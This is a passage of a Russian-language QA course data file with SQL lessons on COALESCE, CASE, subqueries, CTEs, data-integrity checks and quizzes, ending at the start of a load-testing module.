                  type: 'code',
                  lang: 'sql',
                  caption: 'COALESCE и его аналоги',
                  code: `-- PostgreSQL, SQL Server, Oracle, SQLite
COALESCE(a, b)

-- MySQL: IFNULL (только 2 аргумента)
IFNULL(a, b)

-- Oracle: NVL (только 2 аргумента)
NVL(a, b)

-- PostgreSQL: NVL нет, но есть COALESCE
-- SQL Server: ISNULL (2 аргумента)
-- SQLite: IFNULL (2 аргумента)

-- Правило: если сомневаетесь — пишите COALESCE, он работает везде`,
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'CASE: условная логика (шире, чем NULL)',
                  code: `-- Проверка статуса заказа
SELECT
    id,
    CASE status
        WHEN 'paid'      THEN 'Оплачен'
        WHEN 'shipped'   THEN 'Отправлен'
        WHEN 'cancelled' THEN 'Отменён'
        ELSE 'Новый'
    END AS status_ru
FROM orders;

-- С условиями и агрегатами: сколько оплачено и отменено
SELECT
    COUNT(*) FILTER (WHERE status = 'paid')      AS paid_count,
    COUNT(*) FILTER (WHERE status = 'cancelled') AS cancelled_count
FROM orders;

-- Универсально (без FILTER): через CASE
SELECT
    SUM(CASE WHEN status = 'paid'      THEN 1 ELSE 0 END) AS paid_count,
    SUM(CASE WHEN status = 'cancelled' THEN 1 ELSE 0 END) AS cancelled_count
FROM orders;`,
                },
                { type: 'note', text: 'COALESCE — только про NULL. CASE — про любое условие. Если задача «если А, то Б, иначе В» — это CASE. Если «если NULL, то заглушка» — это COALESCE.' },
                {
                  type: 'h3',
                  text: 'CASE в ORDER BY и NULLIF для деления',
                },
                {
                  type: 'code',
                  caption: 'Условная логика в проверках',
                  lang: 'sql',
                  code: '-- Свой порядок статусов в отчёте (не алфавитный)\nSELECT id, status\nFROM orders\nORDER BY CASE status\n    WHEN \'new\'       THEN 1\n    WHEN \'paid\'      THEN 2\n    WHEN \'shipped\'   THEN 3\n    WHEN \'cancelled\' THEN 4\n    ELSE 99\nEND, id;\n\n-- Защита от деления на ноль\nSELECT SUM(total) / NULLIF(COUNT(*), 0) AS avg_check\nFROM orders;\n\n-- Сводка без расширений: FILTER (PostgreSQL) и CASE (портируемо)\nSELECT\n    COUNT(*) FILTER (WHERE status = \'paid\')      AS paid,\n    SUM(CASE WHEN status = \'cancelled\' THEN 1 ELSE 0 END) AS cancelled\nFROM orders;',
                },
                {
                  type: 'p',
                  text: 'CASE без ELSE возвращает NULL — и это влияет и на сортировку, и на агрегат: SUM(CASE ...) без ELSE посчитает NULL как отсутствие, а не как 0. В отчётах с суммами всегда пишите ELSE 0 явно, иначе итог тихо занижается. Сравнение может быть и по равенству (CASE status WHEN ...), и по условию (CASE WHEN total > 1000 THEN ...) — оба вида допустимы в одном запросе.',
                },
                {
                  type: 'note',
                  text: 'NULLIF(a, b) — это «сделать NULL, если равно»: NULLIF(count, 0) защищает деление, NULLIF(trim(name), \'\') нормализует пустые строки. Часто идёт в паре с COALESCE: COALESCE(NULLIF(x, \'\'), \'fallback\').',
                },
              ],
            },
            {
              id: 'qa-l33-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Какая функция вернёт первое не-NULL значение из списка аргументов? (одно имя, заглавными или строчными)',
                accepted: ['coalesce', 'COALESCE', 'Coalesce'],
                placeholder: 'имя функции',
                hint: 'Начинается на CO...',
                explanation:
                  'COALESCE(a, b, c, ...) возвращает первое не-NULL. Это стандарт SQL, работает во всех СУБД. В отличие от IFNULL/NVL/ISNULL, принимает любое число аргументов.',
              },
            },
            {
              id: 'qa-l33-s5',
              title: 'Практика: COALESCE',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Классическая проверка тестировщика: «не потерялась ли сумма заказа, если скидка не указана». COALESCE подставляет 0 вместо NULL, и арифметика работает.' },
                {
                  type: 'sandbox',
                  sandbox: {
                    schema: `CREATE TABLE orders (id INTEGER, total INTEGER, bonus INTEGER);
INSERT INTO orders VALUES
  (1, 1000, 100),
  (2, 2000, NULL),
  (3, 500, 50),
  (4, 300, NULL);`,
                    task: 'Выведите `id` и итоговую сумму `total + bonus` (колонка `final_total`), при этом NULL в `bonus` должен считаться как 0. Отсортируйте по `id`.',
                    solution: 'SELECT id, total + COALESCE(bonus, 0) AS final_total FROM orders ORDER BY id;',
                    expected: {
                      columns: ['id', 'final_total'],
                      rows: [
                        [1, 1100],
                        [2, 2000],
                        [3, 550],
                        [4, 300],
                      ],
                      order: 'order',
                    },
                    hint: 'COALESCE(bonus, 0) — заменяет NULL на 0. Без этого total + bonus для NULL вернёт NULL.',
                  },
                },
                { type: 'note', text: 'Это частая ошибка разработчика: «забыл COALESCE», и сумма заказа отображается как NULL в UI. Тестировщик через SQL быстро видит: «total + bonus = NULL, значит bonus IS NULL». Проверяйте такие поля в чек-листе.' },
                {
                  type: 'p',
                  text: 'Проверка NULL — это два вопроса, а не один: «что покажет UI» и «сколько в БД строк с NULL». Первый закрывается COALESCE в запросе, второй — COUNT(*) FILTER (WHERE bonus IS NULL). Если второй вопрос не задать, COALESCE замаскирует проблему данных. И следите за типом: COALESCE(bonus, 0) вернёт numeric, и в JSON он может уехать как 0.00, а тест будет ждать 0. Для сверки отчётов сравнивайте NULL-безопасно: IS NOT DISTINCT FROM не считает расхождением «пусто = пусто».',
                },
                {
                  type: 'code',
                  caption: 'Сначала измеряем NULL, потом подставляем',
                  lang: 'sql',
                  code: '-- сколько заказов реально без скидки\nSELECT\n    COUNT(*)                                    AS total_orders,\n    COUNT(*) FILTER (WHERE bonus IS NULL)       AS null_bonus,\n    COUNT(*) FILTER (WHERE bonus IS NOT NULL)   AS with_bonus\nFROM orders;\n\n-- и только потом — безопасная арифметика для UI\nSELECT id, total + COALESCE(bonus, 0) AS final_total\nFROM orders\nORDER BY id;',
                },
                {
                  type: 'note',
                  text: 'Если доля NULL в поле растёт от релиза к релизу — это баг загрузки данных, даже когда UI выглядит нормально. Держите такой запрос в наборе проверок после миграций.',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l34',
          title: 'Подзапросы: IN, EXISTS, скалярные',
          minutes: 30,
          steps: [
            {
              id: 'qa-l34-s1',
              title: 'Три вида подзапросов',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Подзапрос — это SELECT внутри другого запроса. Три вида: скалярный (возвращает одно значение), IN (проверка «есть ли во множестве»), EXISTS (проверка «есть ли хоть одна строка»).' },
                { type: 'code', lang: 'sql', caption: 'Скалярный подзапрос (одно значение)', code: '-- Заказы выше среднего чека\nSELECT id, total\nFROM orders\nWHERE total > (SELECT AVG(total) FROM orders)\nORDER BY total DESC;' },
                { type: 'code', lang: 'sql', caption: 'IN: значение в множестве', code: "-- Пользователи с хотя бы одним оплаченным заказом\nSELECT id, email\nFROM users\nWHERE id IN (\n    SELECT user_id FROM orders WHERE status = 'paid'\n);" },
                { type: 'code', lang: 'sql', caption: 'EXISTS: проверка существования', code: '-- Пользователи без заказов (безопаснее NOT IN)\nSELECT u.id, u.email\nFROM users u\nWHERE NOT EXISTS (\n    SELECT 1 FROM orders o WHERE o.user_id = u.id\n);' },
                { type: 'note', text: 'NOT IN с NULL — ловушка. Если в подзапросе есть хотя бы один NULL, NOT IN вернёт пустой результат (NULL ≠ NULL → NULL, весь AND → false). NOT EXISTS надёжнее. Или WHERE user_id IS NOT NULL в подзапросе.' },
                {
                  type: 'h3',
                  text: 'Подзапрос в FROM и LATERAL',
                },
                {
                  type: 'code',
                  caption: 'Подзапрос как таблица и подзапрос, видящий строку',
                  lang: 'sql',
                  code: '-- Подзапрос в FROM: сначала агрегируем, потом соединяем\nSELECT u.email, t.order_count\nFROM users u\nJOIN (\n    SELECT user_id, COUNT(*) AS order_count\n    FROM orders\n    GROUP BY user_id\n) t ON t.user_id = u.id;\n\n-- LATERAL: подзапрос видит текущую строку u\nSELECT u.id, last_order.id, last_order.created_at\nFROM users u\nJOIN LATERAL (\n    SELECT id, created_at\n    FROM orders o\n    WHERE o.user_id = u.id\n    ORDER BY created_at DESC\n    LIMIT 1\n) last_order ON true;',
                },
                {
                  type: 'table',
                  caption: 'Пять форм подзапроса',
                  head: ['Вид', 'Что возвращает', 'Где применять'],
                  rows: [
                    ['Скалярный', 'Одно значение', 'Сравнение с агрегатом, подстановка в SELECT'],
                    ['IN / NOT IN', 'Список значений', 'Фильтр по множеству из другой таблицы'],
                    ['EXISTS / NOT EXISTS', 'Флаг есть/нет', 'Анти-join и semi-join, проверки существования'],
                    ['В FROM', 'Таблицу', 'Предварительная агрегация перед JOIN'],
                    ['LATERAL', 'Таблицу, зависящую от строки', '«Последний заказ на пользователя» без оконных функций'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Скалярный подзапрос, вернувший больше одной строки, — ошибка выполнения more than one row returned, а не «взяли первую». Поэтому в скалярном контексте всегда агрегат или LIMIT 1. В проверках это частая причина падения теста после изменения данных.',
                },
              ],
            },
            {
              id: 'qa-l34-s2',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что вернёт `SELECT id FROM orders WHERE total > (SELECT AVG(total) FROM orders)`?',
                options: [
                  { id: 'a', text: 'Все заказы' },
                  { id: 'b', text: 'Заказы, у которых total больше среднего по всем заказам' },
                  { id: 'c', text: 'Средний чек' },
                  { id: 'd', text: 'Ошибку' },
                ],
                correct: ['b'],
                explanation: 'Скалярный подзапрос `(SELECT AVG(total) FROM orders)` возвращает одно число — средний чек. WHERE total > среднее — оставляет заказы выше среднего.',
              },
            },
            {
              id: 'qa-l34-s3',
              title: 'Проверь себя: EXISTS vs IN',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Почему NOT EXISTS предпочтительнее NOT IN?',
                options: [
                  { id: 'a', text: 'NOT EXISTS быстрее' },
                  { id: 'b', text: 'NOT IN с NULL в подзапросе вернёт пустой результат — NOT EXISTS работает корректно' },
                  { id: 'c', text: 'NOT IN не поддерживается в PostgreSQL' },
                  { id: 'd', text: 'Это одно и то же' },
                ],
                correct: ['b'],
                explanation: 'NOT IN (1, 2, NULL) = «x ≠ 1 AND x ≠ 2 AND x ≠ NULL». Последнее всегда NULL (не true), значит всё условие false → 0 строк. NOT EXISTS такой проблемы не имеет.',
              },
            },
            {
              id: 'qa-l34-s4',
              title: 'Коррелированные подзапросы',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Коррелированный подзапрос ссылается на строку внешнего запроса. Он выполняется для каждой строки внешнего запроса (или оптимизируется планировщиком в JOIN). Классика: «найти заказы, у которых сумма выше средней по этому пользователю».' },
                { type: 'code', lang: 'sql', caption: 'Коррелированный подзапрос', code: '-- Заказы выше среднего чека КАЖДОГО пользователя\nSELECT o.id, o.user_id, o.total\nFROM orders o\nWHERE o.total > (\n    SELECT AVG(o2.total)\n    FROM orders o2\n    WHERE o2.user_id = o.user_id   -- корреляция: o.user_id\n);' },
                { type: 'list', items: ['Коррелированный: ссылается на внешний запрос (o.user_id)', 'Некоррелированный: независимый (AVG(total) по всей таблице)', 'Коррелированный может быть медленным: выполняется для каждой строки', 'Планировщик часто переписывает в JOIN/LATERAL', 'Для «топ-1 по группе» обычно лучше ROW_NUMBER (см. оконные функции)'] },
                { type: 'note', text: 'На собеседовании: «чем коррелированный подзапрос отличается от обычного?» — «коррелированный ссылается на внешний запрос и выполняется для каждой строки (или переписывается в JOIN)». Это база для понимания оконных функций.' },
                {
                  type: 'p',
                  text: 'Коррелированный подзапрос в WHERE планировщик обычно переписывает в semi-join или anti-join, поэтому «он выполняется для каждой строки» — не всегда правда. Смотреть надо на план: EXPLAIN (ANALYZE, BUFFERS) показывает, есть ли Seq Scan по большой таблице и сколько строк реально обработано.',
                },
                {
                  type: 'code',
                  caption: 'EXISTS и проверка плана',
                  lang: 'sql',
                  code: '-- заказы пользователей, которые отключены\nSELECT o.id\nFROM orders o\nWHERE EXISTS (\n    SELECT 1 FROM users u\n    WHERE u.id = o.user_id\n      AND u.is_active = false\n);\n\nEXPLAIN (ANALYZE, BUFFERS)\nSELECT o.id FROM orders o\nWHERE EXISTS (SELECT 1 FROM users u WHERE u.id = o.user_id);\n-- смотрите на loops и actual rows: они показывают, сколько раз\n-- реально выполнялся внутренний узел',
                },
                {
                  type: 'note',
                  text: 'EXISTS не зависит от списка SELECT: SELECT 1 и SELECT * дают одинаковый план. А вот коррелированный подзапрос в списке SELECT (например, (SELECT MAX(created_at) ...)) выполняется на каждую строку результата — это N+1 внутри SQL, и на больших выборках он заметно дороже JOIN.',
                },
                {
                  type: 'p',
                  text: 'На тестовой выборке в 100 строк разница между коррелированным подзапросом и JOIN не видна, на проде — видна сразу. Поэтому в баг-репорт про производительность прикладывайте план на реалистичном объёме, а не «запрос медленный».',
                },
              ],
            },
            {
              id: 'qa-l34-s5',
              title: 'Практика: подзапрос',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Разница между IN и EXISTS на практике: результат один, но семантика разная. EXISTS останавливается на первой найденной строке — быстрее, если строк много.' },
                { type: 'sandbox', sandbox: { schema: "CREATE TABLE users (id INTEGER, email TEXT);\nCREATE TABLE orders (id INTEGER, user_id INTEGER, total INTEGER, status TEXT);\nINSERT INTO users VALUES (1, 'a@x.com'), (2, 'b@x.com'), (3, 'c@x.com');\nINSERT INTO orders VALUES\n  (10, 1, 1000, 'paid'),\n  (11, 1, 500, 'paid'),\n  (12, 2, 2000, 'cancelled'),\n  (13, 3, 300, 'new');", task: 'Через подзапрос найдите email пользователей, у которых есть хотя бы один оплаченный заказ. Колонка: email. Отсортируйте по email.', solution: "SELECT email FROM users\nWHERE id IN (\n    SELECT user_id FROM orders WHERE status = 'paid'\n)\nORDER BY email;", expected: { columns: ['email'], rows: [['a@x.com']], order: 'order' }, hint: 'SELECT email FROM users WHERE id IN (SELECT user_id FROM orders WHERE status = ...)' } },
                {
                  type: 'p',
                  text: 'IN и EXISTS на одинаковых данных должны давать одинаковый набор — это свойство, которым удобно проверять сам запрос. Если наборы расходятся, почти всегда виноват NULL в подзапросе: NOT IN с NULL возвращает пусто, NOT EXISTS работает предсказуемо.',
                },
                {
                  type: 'code',
                  caption: 'Сравнение двух формулировок',
                  lang: 'sql',
                  code: '-- оба запроса должны вернуть один и тот же набор\nSELECT id FROM users\nWHERE id IN (SELECT user_id FROM orders)\nORDER BY id;\n\nSELECT u.id FROM users u\nWHERE EXISTS (SELECT 1 FROM orders o WHERE o.user_id = u.id)\nORDER BY id;\n\n-- а этот запрос «сломается» о NULL в user_id\nSELECT id FROM users\nWHERE id NOT IN (SELECT user_id FROM orders);',
                },
                {
                  type: 'note',
                  text: 'В тестах это правило работает в обе стороны: увидели расхождение — сначала проверьте SELECT user_id FROM orders WHERE user_id IS NULL. В отчёте о баге такая деталь экономит разработчику час. Производительность вторична: NOT IN и NOT EXISTS на маленьких выборках планируются одинаково, поэтому сначала корректность на NULL, потом план.',
                },
                {
                  type: 'mermaid',
                  caption: 'Как выбрать формулировку',
                  code: 'graph TD\n  Q["Нужно проверить существование?"] -->|"Да"| E["EXISTS / NOT EXISTS"]\n  Q -->|"Нет, нужен список"| I["IN / NOT IN"]\n  I --> N{"В подзапросе возможен NULL?"}\n  N -->|"Да"| E2["NOT EXISTS или добавить IS NOT NULL"]\n  N -->|"Нет"| OK["NOT IN безопасен"]',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l35',
          title: 'Практика: типичные запросы тестировщика',
          minutes: 30,
          steps: [
            {
              id: 'qa-l35-s1',
              title: 'Поиск аномалий и «плохих» данных',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Самая частая практическая задача — найти данные, которые не должны существовать. Дубли, отрицательные суммы, «висячие» связи. Вот готовые шаблоны.',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Дубли по email',
                  code: 'SELECT email, COUNT(*) AS cnt\nFROM users\nGROUP BY email\nHAVING COUNT(*) > 1\nORDER BY cnt DESC;',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Заказы с отрицательной суммой или NULL в обязательном поле',
                  code: 'SELECT id, total, status\nFROM orders\nWHERE total < 0\n   OR total IS NULL\n   OR status IS NULL;',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Заказы без позиций (order_items)',
                  code: 'SELECT o.id, o.status, o.total\nFROM orders o\nLEFT JOIN order_items oi ON oi.order_id = o.id\nWHERE oi.id IS NULL;',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Заказы, привязанные к несуществующему пользователю',
                  code: '-- Должно быть 0 строк, если FK работает\nSELECT o.id, o.user_id\nFROM orders o\nLEFT JOIN users u ON u.id = o.user_id\nWHERE u.id IS NULL;',
                },
                {
                  type: 'note',
                  text: 'Первый и четвёртый запросы стоит держать в чек-листе «проверка данных после миграции». Если после миграции они возвращают строки — что-то сломалось. Мини-набор data-integrity проверок.',
                },
                {
                  type: 'h3',
                  text: 'Расширенный набор data-integrity проверок',
                },
                {
                  type: 'p',
                  text: 'Пять запросов ниже — минимальный «санитарный» набор после миграции, импорта или крупного релиза. Каждый возвращает 0 строк, когда данные корректны, и готовые строки для баг-репорта, когда нет. Держите их одним SQL-файлом и запускайте после каждой миграции.',
                },
                {
                  type: 'code',
                  caption: 'Пять инвариантов',
                  lang: 'sql',
                  code: '-- 1. Позиции-сироты\nSELECT oi.id FROM order_items oi\nLEFT JOIN orders o ON o.id = oi.order_id\nWHERE o.id IS NULL;\n\n-- 2. Дубли бизнес-ключа\nSELECT order_number, COUNT(*)\nFROM orders GROUP BY order_number HAVING COUNT(*) > 1;\n\n-- 3. Некорректные количества\nSELECT id, quantity FROM order_items\nWHERE quantity <= 0 OR quantity IS NULL;\n\n-- 4. Даты из будущего\nSELECT id, created_at FROM orders\nWHERE created_at > NOW() + INTERVAL \'5 minutes\';\n\n-- 5. Статусы вне допустимого множества\nSELECT id, status FROM orders\nWHERE status NOT IN (\'new\',\'paid\',\'shipped\',\'cancelled\');',
                },
                {
                  type: 'note',
                  text: 'Инвариант «FK работает» проверяется только при включённых ограничениях: на некоторых стендах их отключают ради скорости заливки, и тогда запрос №1 найдёт сирот, которых на проде быть не может. Уточняйте конфигурацию стенда до того, как заводить баг.',
                },
              ],
            },
            {
              id: 'qa-l35-s2',
              title: 'Сверка: UI / API / БД',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Классическая проверка: сумма из UI = сумма из API = сумма из БД. Для этого SQL-запрос должен восстановить то, что видит пользователь.',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Итоговая сумма заказа по позициям',
                  code: 'SELECT\n    o.id,\n    o.total                    AS stored_total,\n    SUM(oi.quantity * oi.price) AS computed_total,\n    o.total - SUM(oi.quantity * oi.price) AS diff\nFROM orders o\nJOIN order_items oi ON oi.order_id = o.id\nGROUP BY o.id, o.total\nHAVING o.total != SUM(oi.quantity * oi.price);\n-- Если есть строки — сумма в заказе не совпадает с суммой позиций. Это баг.',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'История статусов: заказы, которые «прыгнули» через статус',
                  code: '-- Если бы была таблица order_status_history (order_id, status, changed_at):\nSELECT\n    o.id,\n    MAX(CASE WHEN h.status = \'paid\'      THEN h.changed_at END) AS paid_at,\n    MAX(CASE WHEN h.status = \'shipped\'   THEN h.changed_at END) AS shipped_at\nFROM orders o\nJOIN order_status_history h ON h.order_id = o.id\nGROUP BY o.id\nHAVING MAX(CASE WHEN h.status = \'paid\' THEN 1 ELSE 0 END) = 0\n   AND MAX(CASE WHEN h.status = \'shipped\' THEN 1 ELSE 0 END) = 1;\n-- Заказы, которые отправились, не будучи оплаченными',
                },
                {
                  type: 'note',
                  text: 'Запросы «UI vs БД» — половина работы тестировщика с SQL. Сравните число, найденное в UI, с результатом SELECT SUM(...). Если расходятся — баг в коде, который пишет в БД, или в коде, который читает.',
                },
                {
                  type: 'p',
                  text: 'Сверка чисел почти никогда не бывает «равно»: округление, скидки, налог, разные валюты. В тесте фиксируйте формулу и допуск, а не надейтесь на точное совпадение. Отдельная головная боль — время: в БД обычно UTC, в ответе API может быть ISO с зоной, в UI — локальное.',
                },
                {
                  type: 'code',
                  caption: 'Сверка с допуском и проверка таймзоны',
                  lang: 'sql',
                  code: '-- сверка с допуском на округление: 1 копейка\nSELECT\n    o.id,\n    o.total,\n    SUM(oi.quantity * oi.price) AS computed,\n    ABS(o.total - SUM(oi.quantity * oi.price)) AS diff\nFROM orders o\nJOIN order_items oi ON oi.order_id = o.id\nGROUP BY o.id, o.total\nHAVING ABS(o.total - SUM(oi.quantity * oi.price)) > 0.01;\n\n-- что реально хранится: UTC или локальное время?\nSHOW timezone;\nSELECT id, created_at, created_at AT TIME ZONE \'UTC\' AS utc\nFROM orders ORDER BY id DESC LIMIT 5;',
                },
                {
                  type: 'note',
                  text: 'Если total не сходится с суммой позиций, сначала уточните бизнес-правило: возможно, в total входит доставка или скидка, которой нет в позициях. И только потом заводите баг — иначе половина «расхождений» окажется не багом, а недопониманием.',
                },
              ],
            },
            {
              id: 'qa-l35-s3',
              title: 'CTE (WITH): читаемость вместо вложенности',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Когда подзапросов становится 2–3, запрос превращается в матрёшку. CTE (Common Table Expression) выносит каждый подзапрос в именованный блок WITH — читается сверху вниз, как обычный код.',
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Топ-3 клиента по выручке с их последним заказом',
                  code: 'WITH paid_totals AS (\n    SELECT user_id, SUM(total) AS revenue\n    FROM orders\n    WHERE status = \'paid\'\n    GROUP BY user_id\n),\ntop_users AS (\n    SELECT user_id, revenue\n    FROM paid_totals\n    ORDER BY revenue DESC\n    LIMIT 3\n)\nSELECT\n    u.email,\n    tu.revenue,\n    (SELECT MAX(created_at) FROM orders WHERE user_id = tu.user_id) AS last_order\nFROM top_users tu\nJOIN users u ON u.id = tu.user_id\nORDER BY tu.revenue DESC;',
                },
                {
                  type: 'p',
                  text: 'Читается как рецепт: «сначала посчитали выручку по клиентам (paid_totals), потом взяли топ-3 (top_users), потом соединили с users». Такой запрос проще отлаживать: каждый CTE можно запустить отдельно.',
                },
                {
                  type: 'list',
                  items: [
                    'WITH name AS (...) — именованный подзапрос',
                    'Несколько CTE разделяются запятыми',
                    'CTE видит предыдущие CTE: top_users может использовать paid_totals',
                    'CTE можно использовать в JOIN, в подзапросах, в других CTE',
                    'Рекурсивные CTE (WITH RECURSIVE) — для иерархий (дерево категорий, оргструктура)',
                  ],
                },
                {
                  type: 'h3',
                  text: 'Подготовка и чистка тестовых данных',
                },
                {
                  type: 'code',
                  caption: 'Транзакция как песочница',
                  lang: 'sql',
                  code: 'BEGIN;\n\n-- подготовка: 50 заказов для пользователя 42\nINSERT INTO orders (user_id, status, total, created_at)\nSELECT 42, \'paid\', 1000 + g, NOW() - (g || \' hours\')::interval\nFROM generate_series(1, 50) AS g;\n\n-- проверка, пока транзакция не закоммичена\nSELECT COUNT(*), SUM(total) FROM orders WHERE user_id = 42;\n\n-- чистка: удаляем только то, что создали (по метке в total)\nDELETE FROM orders\nWHERE user_id = 42 AND total BETWEEN 1001 AND 1050;\n\nROLLBACK;   -- или COMMIT, если данные нужны другим тестам',
                },
                {
                  type: 'p',
                  text: 'На тестовой БД допустимы INSERT, UPDATE и DELETE, но с двумя оговорками: всегда в транзакции и всегда с точным фильтром. TRUNCATE быстрее DELETE, однако сбрасывает всю таблицу и не пишет построчно в WAL — на общих стендах его лучше не использовать. RETURNING показывает, что именно изменилось, и экономит отдельный SELECT.',
                },
                {
                  type: 'note',
                  text: 'На проде — только SELECT. PII из прода не выгружайте в тестовые базы: маскируйте (hash/md5, замена email на qa+id@example.com) или используйте синтетические данные. Если PII всё же попало в выборку — не сохраняйте её в артефактах CI и отчётах.',
                },
              ],
            },
            {
              id: 'qa-l35-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте задачу тестировщика и SQL-подход',
                pairs: [
                  { left: 'Найти дубли по email', right: 'GROUP BY email HAVING COUNT(*) > 1' },
                  { left: 'Найти заказы без позиций', right: 'LEFT JOIN order_items WHERE oi.id IS NULL' },
                  { left: 'Сверить сумму заказа с суммой позиций', right: 'SUM(quantity * price) + HAVING diff != 0' },
                  { left: 'Пользователи без заказов', right: 'NOT EXISTS или LEFT JOIN WHERE o.id IS NULL' },
                ],
                explanation:
                  'Четыре классических паттерна: группировка+HAVING для дублей, LEFT JOIN + IS NULL для «сирот», SUM + HAVING для сверки итогов, анти-join для «кого нет». Эти четыре конструкции покрывают 80% проверок данных.',
              },
            },
            {
              id: 'qa-l35-s5',
              title: 'Проверь себя: SQL-паттерны',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие задачи решает `LEFT JOIN ... WHERE right_table.id IS NULL`?',
                options: [
                  { id: 'a', text: 'Поиск «сирот»: строк, у которых нет пары в другой таблице' },
                  { id: 'b', text: 'Поиск пользователей без заказов' },
                  { id: 'c', text: 'Поиск заказов без позиций' },
                  { id: 'd', text: 'Поиск пользователей с заказами' },
                ],
                correct: ['a', 'b', 'c'],
                explanation:
                  '`LEFT JOIN ... IS NULL` — классический anti-join: «кого нет в правой таблице». Это и пользователи без заказов (b), и заказы без позиций (c). А (d) — наоборот, INNER JOIN. На собеседовании QA: «как найти заказы без позиций?» — «LEFT JOIN + IS NULL».',
              },
            },

            {
              id: 'qa-l35-s6',
              title: 'Проверьте контрактный API-тест',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что лучше проверять в API-тесте создания заказа помимо HTTP 201?',
                options: [
                  {
                    id: 'a',
                    text: 'Схему ответа, обязательные поля и сохранённое состояние ресурса'
                  },
                  {
                    id: 'b',
                    text: 'Только время выполнения браузера'
                  },
                  {
                    id: 'c',
                    text: 'CSS-классы кнопки'
                  },
                  {
                    id: 'd',
                    text: 'Случайный порядок JSON-ключей'
                  }
                ],
                correct: [
                  'a'
                ],
                explanation: 'Контрактный тест проверяет статус, схему и наблюдаемый результат. При необходимости отдельный запрос подтверждает сохранение ресурса.'
              }
            },
            {
              id: 'qa-l35-s7',
              title: 'Сопоставьте виды тестовых данных',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте тип данных и способ подготовки.',
                pairs: [
                  {
                    left: 'Фикстура',
                    right: 'Повторно используемый заранее подготовленный набор'
                  },
                  {
                    left: 'Factory',
                    right: 'Генерация валидного объекта с управляемыми параметрами'
                  },
                  {
                    left: 'Seed',
                    right: 'Начальное состояние тестовой БД'
                  },
                  {
                    left: 'Cleanup',
                    right: 'Удаление или откат созданных тестом данных'
                  }
                ],
                explanation: 'Фикстуры и factories ускоряют подготовку, seed задаёт исходное состояние, cleanup не даёт тестам влиять друг на друга.'
              }
            },
            {
              id: 'qa-l35-s8',
              title: 'Код: проверка HTTP и схемы',
              type: 'quiz',
              quiz: {
                kind: 'code',
                question: 'Дополните тест: проверьте статус ответа и валидируйте тело через схему.',
                starterCode: 'const response = await request.get("/orders");',
                placeholder: 'expect(response.status()).toBe(200); const body = await response.json(); OrderListSchema.parse(body);',
                mustInclude: [
                  {
                    pattern: 'response\\.status\\(\\)',
                    message: 'Проверьте HTTP status'
                  },
                  {
                    pattern: 'response\\.json\\(\\)',
                    message: 'Прочитайте JSON'
                  },
                  {
                    pattern: 'Schema\\.parse\\(',
                    message: 'Проверьте тело схемой'
                  }
                ],
                explanation: 'Проверка только статуса не защищает от breaking changes в JSON. Схема должна быть частью API-контракта теста.'
              }
            },
            {
              id: 'qa-l35-s9',
              title: 'Снизьте flaky tests',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие меры уменьшают нестабильность автотестов?',
                options: [
                  {
                    id: 'a',
                    text: 'Ждать наблюдаемое состояние вместо фиксированного sleep'
                  },
                  {
                    id: 'b',
                    text: 'Изолировать тестовые данные и ресурсы'
                  },
                  {
                    id: 'c',
                    text: 'Использовать повтор теста как единственный способ скрыть проблему'
                  },
                  {
                    id: 'd',
                    text: 'Собирать trace, логи и скриншоты при падении'
                  }
                ],
                correct: ['a', 'b', 'd'],
                explanation: 'Ожидание условия и изоляция устраняют гонки. Артефакты помогают найти причину. Retry может быть диагностикой, но не лечит нестабильный тест.'
              }
            },
            {
              id: 'qa-l35-s10',
              title: 'Проверьте параллельный запуск',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Как называется свойство теста, при котором он не зависит от порядка выполнения других тестов?',
                accepted: [
                  'изоляция',
                  'test isolation',
                  'изоляция тестов'
                ],
                placeholder: 'independent',
                hint: 'Ключевое понятие — тест не должен делить изменяемое состояние с соседями.',
                explanation: 'Изоляция тестов достигается уникальными данными, независимыми ресурсами и корректным cleanup.'
              }
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m5 — Нагрузочное тестирование (было qa-m10)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m5',
      title: 'Нагрузочное тестирование',
      lessons: [
        {
          id: 'qa-l36',
          title: 'Зачем и какие бывают нагрузочные тесты',
          minutes: 25,
          steps: [
            {
              id: 'qa-l36-s1',
              title: 'Пять видов нагрузочных тестов',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: '«Нагрузочное тестирование» — общее слово для пяти разных сценариев. На собеседовании почти всегда просят назвать их и объяснить разницу. Это первое, что отличает «читал статью» от «реально делал».',
                },
                {
                  type: 'mermaid',
                  caption: 'Пять видов нагрузочных тестов',
                  code: `graph LR
                    Load["Load<br/>постоянная нагрузка<br/>30–60 мин"]
                    Stress["Stress<br/>растём до предела"]
                    Spike["Spike<br/>0→1000 за 10 сек"]
                    Soak["Soak<br/>8–24 часа"]
                    Smoke["Smoke<br/>10–50 users, 5 мин"]`,
                },
                {
                  type: 'p',
